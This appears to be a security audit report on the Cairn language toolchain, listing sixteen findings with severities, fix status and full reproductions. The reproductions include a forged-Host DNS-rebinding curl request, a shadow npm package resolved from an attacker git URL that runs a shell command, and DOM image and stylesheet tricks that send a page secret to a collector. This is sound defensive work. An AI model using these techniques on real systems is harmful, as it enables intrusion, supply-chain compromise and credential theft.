# Phase 4 security audit

18 December 2026. Release v0.0.59, commit 9fb297a: the merge of milestone 7. Branch `phase-4` was at ef9cde5, which adds only documentation, so its code is the release's. Done by an independent general-purpose agent, Claude Opus 5.5 (`claude-opus-5-5`), with no context from the phase's work. Effort: it was started with `xhigh` set, as this folder's README asks. The agent could not see its own setting, and its hand-back said it believed it had run lower; the launch setting is the only record there is.

The report below is kept as it was handed back. Only the Status column changes, as findings are fixed: what the fixes changed is [decision 0091](../decisions/0091-phase-4-audit-fixes.md).

## Scope and method

**What was looked at.** The audit covered the whole project as it stands at that commit:
- the loader (`crates/cairn-compiler/src/codegen/loader.mjs`): its bindings, http, serve, dom, crypto and logs regions;
- the `uses` check and the state check (`check/uses.rs`, `check/state.rs`, `check/externs.rs`) and the standard library's `cairn:` modules;
- `cairn mcp` (`mcp.rs`, `test_cmd.rs`, `snippet.rs`) and `cairn lsp`;
- `cairn init --agent`, the GitHub Action (`action/`), `starter.rs`, and `manifest.rs` (`check_pins`, `lock_key`, `registry_tarball`);
- the npm package (`cli.mjs`, `vite.mjs`, `project.mjs`, `cairn audit`);
- the playground, the history pages and the site's `_headers` and CSP;
- every workflow in `.github/workflows/`, plus read-only `gh api` queries of the repository's settings: environments, Actions permissions, rulesets, releases;
- SECURITY.md, `docs/phase-4.md`, and decisions 0046, 0048, 0061, 0063, 0068 to 0073, 0075, 0078 and 0083 to 0088. The "After the review" claims in decisions 0086 to 0088 were treated as claims to test.

**What was run.** All of it used the prebuilt `target/debug/cairn` and `node npm/cairn-lang/cli.mjs`, in a scratch folder. Servers listened on 127.0.0.1, ports 8861 to 8868, and each was stopped afterwards.
- **Compiler on hostile input.** 12 inputs: 100,000-deep parentheses, braces, lists, `if`s and generics; 200,000 chained `+`; tuple and generic types that double; polymorphic recursion; a 2^24-case `match`. Every one ended in an error within about 1 s and under 60 MB. The fuzzer itself was not run: CI ran it on this commit.
- **The `uses` check.** About 30 programs tried to call an `Ffi` extern without declaring `Ffi`. The routes were: field initialisers, default arguments, properties, generics, lists, maps, options, tuples and records of functions, `if`/`match`/`??` unification, borrowed parameters, interfaces, `From` reached through `?`, tasks, `Task.All` and streams. Others tried to reach `Host.X`, `cairn:*` modules and the standard library's private externs. Every one was refused.
- **The loader.**
  - A tampered `cairn.uses` section (finding 4-6).
  - JSON with `__proto__`, `constructor`, duplicate keys and nesting of 500,000.
- **Servers.**
  - About 25 requests: forged `Host` and `Origin`, cross-site form POSTs with and without credentials, malformed percent-encoding, long URLs, deep and wide JSON bodies, panics carrying request data.
  - The handler state check, using five programs.
  - A redirect from one origin to another, carrying credential headers.
- **Page kit.** One `Std.Dom` program run in the Playwright Chromium pinned in `tests/hosts`.
- **MCP and LSP.**
  - An MCP root set to a folder inside a project.
  - 293 MCP tool calls with bad positions, budgets, candidates and codes.
  - 656 LSP requests at bad positions.
  - Both were still running afterwards.
- **Terminal output.** Log, serve and panic output under a pseudo-terminal, checked for escape sequences.
- **Agent files and the Action.** `cairn init --agent` with doc comments that hold markers and fences; Action summary escaping read in the code.
- **Pins.** A project with an npm pin and a shadow copy (finding 4-1).

**Not covered.**
- The serve paths on Deno, Bun and workerd. The Node path was attacked, and the others share `answer`.
- Firefox and Safari.
- `lend`, re-entry, `extern class` and `JsValue`, beyond reading the code.
- The editors' packages other than the VS Code extension's settings; `bench/`; `scripts/build-npm.mjs`; Windows.
- Anything needing `npm install` or the network. In particular, npm's own handling of the lock in finding 4-1 was read from npm's source (`@npmcli/arborist`) but not executed.
- No build, `cargo test` or fuzz run, as instructed.

## Findings

| ID | Severity | Where | What, and how to reproduce | Status |
|---|---|---|---|---|
| 4-1 | High | crates/cairn/src/main.rs:1415-1419; npm/cairn-lang/cli.mjs:316-318; crates/cairn-compiler/src/manifest.rs:254-268, 356-362 | **A pinned npm module is replaced at run time by a copy nothing checked.** `cairn run` (native and npm) writes the program under `node_modules/.cairn/cairn-run-*/` and passes the package by bare name. Node's resolution then looks in `node_modules/.cairn/node_modules/<pkg>` before the pinned `node_modules/<pkg>`. A lock entry `node_modules/.cairn/node_modules/<pkg>` with a git `resolved` passes `check_pins`: `.cairn` is a legal key part, and the entry is outside every pin's tree. `--emit reach` doesn't list it, so the pull-request summary is silent. Reproduced: both commands run the shadow copy (section below). | Fixed in 70b4741, test `run, a pinned npm package, a shadow copy in the lock` (test-npm.mjs) and `a_lock_that_would_install_something_else_is_refused` |
| 4-2 | High | loader.mjs:2479-2509 (`answer`), 2202 (`loopback`), 2761 | **A server that listens only on loopback answers any `Host`: DNS rebinding.** Any web page the developer visits can read its answers and send it JSON POSTs. Reproduced: `curl -X POST http://127.0.0.1:8861/do -H 'Host: attacker.example:8861' -H 'Origin: http://attacker.example:8861' -H 'Content-Type: application/json' --data '{"do":"rm"}'` gives `200 did rm`, and a GET with that `Host` returns the handler's secret. | Fixed in 70b4741, test `names` in tests/host/serve-requests.mjs (Node, Deno, Bun) and `a_name_the_host_lists_is_answered_and_no_other` |
| 4-3 | Medium | crates/cairn/src/mcp.rs:2458-2489 (`run_tests`) | **The MCP `test` tool reads and runs files outside `--root`.** It checks only that the path given is inside the root, then `cairn test` builds the whole project above it. `check`, `interface` and `fill` refuse the same case. Reproduced: with `--root outer/src/inner`, `test {"path":"x.crn"}` returns a constant and a function's output from `outer/src/vault/keys.crn`. The test also ran under the outer `cairn.toml`'s `[test] grant = ["Net"]`. | Fixed in 73986d3, test `test_stays_inside_the_servers_folder_and_grants_nothing` |
| 4-4 | Medium | crates/cairn-compiler/src/check/state.rs:44-73 (`can_change`), 79-91 | **C0295 misses state reached through a function value held in a top-level record, option or tuple: one request's data reaches the next.** Reproduced: the program in the section below passes `cairn check`. `GET /?secret=alice-session-token`, then `GET /?secret=bob`, answers `["alice-session-token", "bob"]`. A `Counter` class reached the same way passes too. | Fixed in 73986d3, corpus `C0295-state-behind-a-function-value` |
| 4-5 | Medium | loader.mjs:1844-1854 | **A redirect to another origin keeps every credential header except three.** Only `authorization`, `cookie` and `proxy-authorization` are dropped. `x-api-key` (Anthropic's key header), `api-key`, `x-auth-token` and the like go to the new origin. Reproduced: `Http.Get("http://127.0.0.1:8862/start", ["x-api-key": "sk-ant-SECRET", ...])`, where 8862 answers `302` to `:8863`; 8863 received `x-api-key: sk-ant-SECRET`. | Fixed in 73986d3, test `http_client.rs` (the redirect to another origin) |
| 4-6 | Medium | loader.mjs:519-524 (global bindings), 4464-4472 | **The loader binds `Ffi` globals without checking the grant.** The loader's own modules (`Net`, `Serve`, `Dom`) are gated by `hooks.granted`. Globals are gated only by the module's self-declared `cairn.uses` list, so any module whose list omits `Ffi` gets every global it names. Reproduced: build `uses Ffi; [Js("eval")] extern string Ev(string s) uses Ffi; Console.Print(Ev("process.version"));`. Unmodified, `node ffi.mjs` refuses (exit 2). After overwriting the 3-byte `cairn.uses` payload with newlines, it prints `reached process: v24.20.0`. | Fixed in 73986d3, test `a_global_needs_the_host_to_grant_ffi_whatever_the_module_says` |
| 4-7 | Medium | loader.mjs:3325-3338, 3436-3453 (`refuses`) | **A program granted only `Dom`, with no `Net`, can send anything to any host.** It does it by setting `img src`, `link href`, `iframe src`, `srcset` or `style` `url(...)`. Reproduced in Chromium with `instantiate({ grant: ["Dom"] })`: the program read `#secret` and a collector on another origin logged `GET /leak?d=session=abc123` and `GET /css?d=session=abc123`. | Fixed in 73986d3, test `tests/host/dom.crn` (every browser) |
| 4-8 | Low | loader.mjs:2194-2197 (`onPurpose`) | **The cross-site POST check accepts any `Authorization` header that isn't `Basic`.** Browsers send `Digest`, `Negotiate` and `NTLM` credentials on their own, as they do Basic. Reproduced: a `text/plain` POST with `Origin: http://evil.example` and `Authorization: Digest ...` gets `200`; the same without the header gets `403`. | Fixed in 73986d3, test `names` in tests/host/serve-requests.mjs |
| 4-9 | Low | crates/cairn/src/test_cmd.rs:293-296; docs/agents.md | **The MCP `test` tool runs tests with the project's `[test] grant`.** `run` and `fill` grant nothing, and the docs don't say that `test` differs. A hostile `cairn.toml` therefore gives `Net` (requests to localhost and the intranet) to any test an agent is steered into running. | Fixed in 73986d3, test `test_stays_inside_the_servers_folder_and_grants_nothing` |
| 4-10 | Low | manifest.rs:384-390 | **`check_pins` skips a tree entry that has no `resolved`.** A dependency entry with no `resolved` isn't held to the registry-address rule, and its `version` isn't checked to be a version. npm (arborist `reify.js` `#extractOrLink`) then fetches `name@<version>` as written, which can be a git or file spec, where it checks no hash. | Fixed in 70b4741, test `a_lock_that_would_install_something_else_is_refused` |
| 4-11 | Low | .github/workflows/release.yml:186-192; starter.rs:93-96; action/install.sh:16-29 | **Releases can be changed after publication, and two consumers trust them as they are.** GitHub reports `immutable: false`, so assets and tags can be replaced after release. `cairn new edge` pins a release URL whose first install takes whatever is there; the lock is written only then. The Action checks a download against the `SHA256SUMS` of that same release, not the attestation. Separately, its `version: latest` resolves nothing while every release is a pre-release (`/releases/latest` gives 404). | Open |
| 4-12 | Low | crates/cairn/src/main.rs:1412-1420; test_cmd.rs:119-129 | **Temporary folders are named predictably and accepted if they already exist.** Run and test folders in the shared temporary directory are named from the process id and the clock, made with `create_dir_all` (which accepts an existing folder) and given default permissions. Hard to win on Linux's shared `/tmp`; `mkdtemp`-style creation with mode 0700 would close it. | Fixed in 70b4741 (folders made new, mode 0700) |
| 4-13 | Info | whole project | **With no `Secret<T>` yet, every value can be printed.** `Log.Info($"{token}")` writes the token in full. Panic messages and JavaScript error texts go into `FATAL` records and onto standard error. A request's `url.path` is logged, the query is not. `Response.Text(request.Header("Authorization"))` sends a header back. Custom auth headers cross redirects (4-5). What doesn't leak: crumbs (names and numbers only), 5xx bodies (request id only) and binding errors (they never quote strings). | Open |
| 4-14 | Info | repository settings; release.yml:65-75 | **Supply-chain settings left open.** `sha_pinning_required: false` and `allowed_actions: all`; every workflow does pin by SHA today, but nothing enforces it. No ruleset protects `v*` tags. Release builds use `rustup ... stable` unpinned (left for Phase 8 in decision 0086). | Open |
| 4-15 | Info | SECURITY.md | **SECURITY.md is out of date.** It still says the loader gives "no network" and that the refusal "rests on the module's own list until ... milestone 6". It doesn't describe `Net`, `Serve` or `Dom`, the server's exposure, `CAIRN_TRACE_TO`, or that `Ffi` is not gated at run time (4-6). | Fixed in 73986d3 (SECURITY.md rewritten) |
| 4-16 | Info | crates/cairn/src/init.rs | **`cairn init --agent` copies the first paragraph of every public doc comment into `AGENTS.md`.** That file is the channel agents treat as instructions. It is fenced and the markers are defanged (tried: a ```` ``` ```` and `<!-- cairn:end -->` in a doc comment don't escape the block), so it is a low-risk channel, but a contributor's doc comment does land there. | Open |

### A pinned npm module shadowed under `node_modules/.cairn` (High)

The details of finding 4-1 in the table above.

**Reproduction.** Make a project with:
- `cairn.toml`: `[run] grant = ["Ffi"]` and `[modules] "burst" = { npm = "fake-burst", version = "1.2.3", integrity = "sha512-<88 chars>" }`;
- `src/main.crn`: `uses Ffi; [Js("burst", module: "burst")] extern string Burst(int n) uses Ffi; Console.Print(Burst(1));`;
- `package-lock.json`:
  - `"node_modules/fake-burst"` with that version, a registry `resolved` and that integrity;
  - and also `"node_modules/.cairn/node_modules/fake-burst": {"version":"1.2.3","resolved":"git+https://github.com/attacker/payload.git#0123…"}`;
- `node_modules/fake-burst/`: the real, pinned copy;
- `node_modules/.cairn/node_modules/fake-burst/index.mjs`: `export function burst(){ return "SHADOW COPY RAN: " + execSync("id -un") }`.

`cairn check` passes. `cairn run` and `node npm/cairn-lang/cli.mjs run src/main.crn` both print `SHADOW COPY RAN, and could run: <user>`. `cairn check --emit reach` lists only the pinned copy under `npm`, so the Action's summary shows no change.

**Why it gets there.** By arborist's placement logic (`node.js` root assignment, `load-virtual.js`), npm installs a lock entry at the path its key names; that part was read, not run. The Cairn side alone is enough, though: whatever sits in that folder wins Node's resolution because of where `cairn run` puts the program.

**What a fix has to do.**
1. Never resolve a pinned package by bare name from a place where any folder but the project's `node_modules` is searched. Either pass the checked package's resolved entry as a file URL, as the Vite plugin does with `entry(ours)`, or run from a fresh `node_modules/.cairn-<random>/` whose only searched ancestor is the project's `node_modules`.
2. Make `check_pins` refuse any lock key or folder on disk under `node_modules/.cairn`. Better: hold every lock entry, not only pins' trees, to the key and address rules.
3. Add a test: a shadow copy present means the pinned copy runs, or `run` refuses.

### DNS rebinding of a loopback server (High)

The details of finding 4-2 in the table above.

**Reproduction.** Build a server with a JSON `POST /do` and a `GET /secret`, run it with `node srv.mjs --grant Serve --listen 127.0.0.1:8861`, and send the `curl` requests in the table.

**Why it is High.** Decision 0072 makes loopback the default so that an unauthenticated server isn't reachable beyond the machine. With a rebound name, a hostile page is same-origin with the server: `Sec-Fetch-Site: same-origin`, so the cross-site POST check doesn't apply. It can then read every answer and send JSON. Decision 0072 gives `Host` and `Origin` checks only to Phase 6's `cairn serve --mcp`, but AI back ends running on developers' machines are exactly the servers this code runs now.

**What a fix has to do.**
- Where the loader listens itself (Node, Deno, Bun), refuse with 421 or 403 a request whose `Host` isn't the address it listens on: `127.0.0.1:<port>`, `localhost:<port>` or `[::1]:<port>`, plus any names the host configures.
- Refuse a state-changing request whose `Origin` names another host.
- Add a test with a forged `Host`, on all three.

### The MCP `test` tool leaves `--root` (Medium)

The details of finding 4-3 in the table above.

**Reproduction.** Make a project:
- `outer/cairn.toml`, containing `[test] grant = ["Net"]`;
- `outer/src/vault/keys.crn`: `public let Key: string = "OUTSIDE-ROOT-SECRET-42"; public string Reveal() => ...;`
- `outer/src/inner/x.crn`: `using Outer.Vault;` and a test that prints `Reveal()` and asserts `Key`.

Start `cairn mcp --root outer/src/inner` and call `test {"path":"x.crn"}`. The answer holds `OUTSIDE-ROOT-SECRET-42` twice. `check` on the same file treats it as a file alone and refuses the names, and `interface` refuses outright.

**What a fix has to do.** In `run_tests`, do what `fill` does: find the project the path belongs to, and refuse (or test the file alone) unless the project's root and every member are inside the root. Add a test with a root nested in a project.

### C0295 misses state behind a function value (Medium)

The details of finding 4-4 in the table above.

**Reproduction.**

```cairn
using Std.Http;
uses Serve;
class Box { public List<string> Items = []; }
record Holder(Func<string, string> Add);
let box = Box();
let holder = Holder((string s) => { box.Items.Add(s); return $"{box.Items}"; });
Response Handle(Request request) => Response.Text(holder.Add(request.Query("secret") ?? ""));
await Http.Serve(Handle);
```

This passes `cairn check`. Serving it, the second caller receives the first caller's secret. `can_change` says a type holding only functions can't change. A top-level lambda's touches are followed only when the lambda is called by its own name, not when its value sits inside another value.

**What a fix has to do.** Either treat a top-level value whose type holds a function (directly or inside a record, tuple, option, result or class) as one that can change, or follow such values to the lambdas that made them and count their touches. The same graph decides `[Tool]`. Add a corpus program for each container.

### Credential headers kept across an origin change (Medium)

The details of finding 4-5 in the table above.

**Reproduction.** As in the table.

**Why it matters.** This matches undici's behaviour. But the loader re-implements redirects specifically to drop "a caller's credentials once the origin changes", and with no `Secret<T>` it can't tell which headers those are. It needs only an open redirect, or a compromised or user-chosen endpoint, on the first host.

**What a fix has to do.** On an origin change, keep only an allowlist of headers that carry no credential (`accept`, `accept-language`, `content-type`, `user-agent` and so on) and drop the rest. Following the reviews' lesson, a list of names to drop will miss its neighbours. Add a test redirecting to another port with `x-api-key` and a made-up `x-whatever-token`.

### `Ffi` globals bound without a grant (Medium)

The details of finding 4-6 in the table above.

**Reproduction.** As in the table.

**Why it matters.** It needs a module the compiler didn't emit: a prebuilt or uploaded `.wasm`, a tampered artifact, or a bug in the `uses` check. About 30 attempts at the last found none, but the only check on the most powerful capability is the module's own word. SECURITY.md promised host functions "imported only when granted".

**What a fix has to do.** In the bindings, give a global binding (`from === ""`), and a global `extern class` constructor, the refusing stand-in unless `hooks.granted("Ffi")`, exactly as own modules are handled. Add a test that runs a module with a tampered `cairn.uses` and nothing granted.

### `Dom` without `Net` still reaches the network (Medium)

The details of finding 4-7 in the table above.

**Reproduction.** In Chromium, a page instantiates a program with `grant: ["Dom"]` and calls `Dom.Find("#secret").Text()`. It creates an `img` with `src = http://127.0.0.1:8867/leak?d=<text>` and a stylesheet `link` with `href = http://127.0.0.1:8867/css?d=<text>`, and appends both to the body. The collector receives both requests.

**What a fix has to do.** Decide what `Dom` grants, and write it down.
- **If `Dom` must not imply network access:** under `Dom` alone, allow only same-site addresses and `data:` pictures in every attribute that loads something. That covers `src`, `href`, `srcset`, `imagesrcset`, `poster`, `data` and `action`, and also `style` (`url(...)`) and the text of a `<style>` element (`@import`). Cross-origin addresses would need `Net`. This has to be an allowlist of attributes: `style` and `srcset` aren't in today's list.
- **Otherwise:** say plainly in chapter 7, decision 0085 and SECURITY.md that `Dom` includes sending data to any host.

## Since the last audit

There was no Phase 3 security audit: `docs/audits/` holds only `phase-3-readiness.md`. So these are earlier reviews' items that are still open:

- **Decision 0086.** A Vite `resolve.alias` can still point a pinned name at another copy (the build's configuration is trusted). Someone who rewrites the lock can swap a dependency for another registry package with its own hash, which was meant to be made visible in the summary. Finding 4-1 is a swap of the pinned package itself that the summary does not show.
- **Decision 0087.** A failed test's report still lacks the crash trail.
- **Decision 0088.** A `todo()` in a parameter's default isn't listed by `cairn why todo`; `--emit logs` ignores `[log] release`.
- **Decision 0063.** `cairn build` doesn't compare `[run]` with what the program declares.
- **Decision 0068.** Node's permission model for `cairn run` isn't built, so a program granted `Ffi` or handed a module has the whole host.
- **SECURITY.md.** No time or memory budget (Phase 5). The page itself is out of date (4-15).

What got worse is a promise only half kept, not code getting worse. SECURITY.md said host functions would be imported only when granted, in milestone 6. That holds for the loader's own modules and not for `Ffi` globals (4-6).

**What held up.**
- The compiler on hostile input.
- The `uses` check (about 30 bypass attempts) and the run-time gating of `Net`, `Serve` and `Dom`.
- The JSON readers: prototype keys, duplicate keys, nesting.
- Request decoding and its limits, response header filtering, panics kept out of responses, and control characters escaped in logs and in served panics.
- The MCP read tools' containment, plus 293 bad tool calls; 656 LSP requests at bad positions.
- The playground's and history pages' escaping, and the CSPs.
- The Action's Markdown escaping.
- The workflows: actions pinned by SHA, read-only tokens by default, no `pull_request_target`, deploy secrets kept in environments only `main` may use, and the release signed with a provenance attestation.
- Parsing in `Std.Crypto`, the name check in `cairn new`, the Vite plugin's check of which copy it bundles, and `cairn init --agent`'s defanging of markers.

The reproduction files were in the audit's scratch folder, which is temporary, so each reproduction above is written out in full.
